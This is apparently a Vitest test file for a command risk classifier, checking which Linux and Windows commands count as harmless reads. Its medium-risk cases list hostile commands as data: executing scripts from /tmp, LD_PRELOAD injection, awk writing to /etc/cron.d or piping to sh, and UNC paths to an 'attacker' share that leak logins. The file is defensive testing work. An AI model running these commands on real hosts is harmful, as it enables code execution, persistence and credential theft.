import { describe, expect, it } from "vitest";

import { classifyCommandRisk } from "@/lib/command/risk-classifier";

describe("what makes a program that reads more than a read", () => {
  it.each([
    "uptime & bash /tmp/x.sh",
    "ps aux & ./run.sh",
    "ls & perl -we 'system(1)'",
    "cat <(bash /tmp/x.sh)",
    "LD_PRELOAD=/tmp/x.so cat /etc/hostname",
    "PATH=/tmp ls",
    "GIT_EXTERNAL_DIFF=/tmp/x.sh git diff",
    "rg --pre=bash x /tmp",
    "git log --output=/etc/cron.d/x",
    "git diff --no-index --output=/tmp/out a b",
    "git diff --ext-diff",
    "git show --textconv HEAD:foo",
    "git tag v9",
    "git branch newbranch",
    "uniq /tmp/a /var/www/html/index.html",
    "dmesg -w",
    "dmesg --follow",
    "ss -K dst 1.2.3.4",
    "awk 'BEGIN {system(\"id\")}'",
    "awk '{print > \"/etc/cron.d/x\"}' /tmp/a",
    "awk '{print | \"sh\"}' /tmp/a",
    "awk -f /tmp/x.awk /tmp/a",
  ])("does not rate %s as a read", (command) => {
    expect(classifyCommandRisk(command, "LINUX").level).toBe("medium");
  });

  it.each([
    "LC_ALL=C ls -la /var/log",
    "rg error /var/log/syslog",
    "uniq -c /var/log/syslog",
    "git branch -a",
    "git tag -l",
    "ss -tlnp",
    "cat /var/log/syslog 2>&1 | tail -n 10",
    "awk -F: '$3 >= 1000 {print $1}' /etc/passwd",
  ])("rates %s as a read", (command) => {
    expect(classifyCommandRisk(command, "LINUX").level).toBe("low");
  });

  // A network path hands this host's login to whoever answers.
  it.each([
    "type \\\\attacker\\share\\x",
    "Get-ChildItem -Path \\\\evil\\s",
    "Get-Content C:\\logs\\app.log -Wait",
    "Get-Process -ComputerName target",
  ])("does not rate %s as a read on Windows", (command) => {
    expect(classifyCommandRisk(command, "WINDOWS").level).toBe("medium");
  });
});
